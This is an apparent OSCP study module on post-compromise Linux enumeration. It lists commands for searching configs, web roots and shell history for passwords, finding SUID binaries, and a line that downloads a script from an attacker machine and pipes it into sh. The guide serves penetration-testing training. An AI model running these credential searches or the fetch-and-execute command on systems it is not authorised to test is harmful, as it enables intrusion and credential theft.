# Linux Host Enumeration

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Linux Operating System Fundamentals](01-linux-fundamentals.md)  
> **Estimated Study Time:** 2.5 hours  
> **OSCP Relevance:** Critical (The bridge between low-privilege initial shell access and successful privilege escalation)

---

## Learning Objectives
- [ ] Implement a structured, manual Linux host enumeration methodology.
- [ ] Enumerate environment variables, PATH configuration, and shell history.
- [ ] Search for passwords in configuration files, web roots, and database connections.
- [ ] Audit logs, mounted filesystems, and unmounted disk partitions.
- [ ] Balance automated enumeration scripts (LinPEAS) with manual verification.

---

## 1. What Is It?
Linux host enumeration is the systematic inspection of a compromised Linux system to discover configuration flaws, exposed credentials, weak permissions, and privilege escalation vectors. It transforms an initial low-privilege shell into actionable leads.

## 2. Why Does It Matter?
Automated tools like LinPEAS output thousands of lines of color-coded text, which can easily overwhelm a tester. Understanding what to look for manually allows you to verify findings, filter false positives, and identify subtle misconfigurations that automated scripts overlook.

## 3. How Does It Work?
Structured Linux enumeration follows seven investigative categories:
```text
1. System & Kernel       (OS release, kernel version, architecture)
2. Identity & Privileges (whoami, id, sudo -l, groups)
3. Users & History       (users with shells, .bash_history, sudoers)
4. Environmental Data    (env, PATH, active exports)
5. Sensitive Files       (configs, databases, backups, SSH keys)
6. Running Software      (processes, internal listening ports, cron)
7. Storage & Mounts      (fstab, mounts, NFS shares)
```

## 4. Technical Deep Dive
### Manual Enumeration Command Checklist
```bash
# 1. System Info
uname -a
cat /etc/os-release

# 2. User & Environment
id
sudo -l
env
echo $PATH

# 3. Shell History & User Files
history
cat ~/.bash_history
ls -la /home/

# 4. Searching for Credentials in Configs
grep -r -i "password" /var/www/html/ 2>/dev/null
grep -r -i "db_pass" /var/www/ 2>/dev/null
find / -name "*.conf" -o -name "*.config" 2>/dev/null | grep -v "/usr" | grep -v "/lib"

# 5. Network & Internal Ports
ss -tuln
ip a
cat /etc/hosts
arp -a

# 6. Periodic Tasks
cat /etc/crontab
ls -la /etc/cron*

# 7. SUID & Capabilities
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

### Staging Automated Scripts
When manual checks are complete, deploy automated helpers:
```bash
# On Kali:
python3 -m http.server 80

# On Target:
curl http://<kali_ip>/linpeas.sh | sh
```
*Rule*: Never treat automated script findings as proof; always verify the candidate path manually before executing exploits.

## 5. Enumeration Perspective
When analyzing LinPEAS output, focus on **95% Red/Yellow** (high-probability) findings first:
- Writable `/etc/passwd` or `/etc/shadow`.
- Plaintext passwords in configuration files.
- Unusual SUID binaries not listed in default GTFOBins.
- Active internal listening ports.

## 6. Attack Perspective
Host enumeration provides the raw ingredients for privilege escalation: finding database credentials allows dumping user password hashes; finding an SSH private key allows logging in as another user; finding an unusual SUID binary enables root breakout.

## 7. Defensive Perspective
Harden systems by removing bash history logging (`HISTFILESIZE=0`), enforcing strict file permissions on `/var/www` and `/etc`, restricting `sudo` permissions, and deploying auditd to log suspicious command executions.

## 8. Real-World Example
On an exam machine, manual inspection of `/home/dev/.bash_history` revealed:
```bash
mysql -u root -p'DatabaseSuperPassword2026!'
```
Testing that password with `sudo -l` for user `dev` revealed full `(ALL : ALL) ALL` root access.

## 9. Practical Lab Exercise
- **Objective**: Perform manual host enumeration on a lab target.
- **Procedure**:
  1. Obtain a low-privilege shell on a target Linux VM.
  2. Execute the 7-step manual checklist above.
  3. Record all discovered credentials, SUID binaries, and internal ports in your study log.

## 10. Common Mistakes
- Running LinPEAS immediately and blindly running every suggested exploit without understanding the underlying vulnerability.
- Overlooking `.bash_history` or hidden files in `/home/user/`.

## 11. Related Concepts
- [Linux Operating System Fundamentals](01-linux-fundamentals.md)
- [Linux Privilege Escalation Techniques](06-linux-privesc.md)
- [Host Credential Discovery & Harvesting](../08-credentials/01-credential-discovery.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To systematically uncover privilege escalation paths without relying solely on automated scripts.
### Where does it appear during enumeration?
Immediately after gaining initial shell access on Linux.
### How could it become part of an attack path?
Uncovering credentials in configuration files or history logs.
### Which later OSCP topic depends on it?
Linux privilege escalation and credential harvesting.

## 13. Key Takeaways
- Perform manual checks (`id`, `sudo -l`, `env`, `history`, `ss -tuln`) before running automated scripts.
- Check `.bash_history` and web configuration files for credentials.

## 14. Knowledge Check
1. What command finds all files ending in `.conf` while suppressing permission denied errors?
2. Why should automated enumeration scripts always be confirmed manually?

## Sources
- LinPEAS - Linux Privilege Escalation Awesome Script.
- OffSec PEN-200 Linux Enumeration Module.
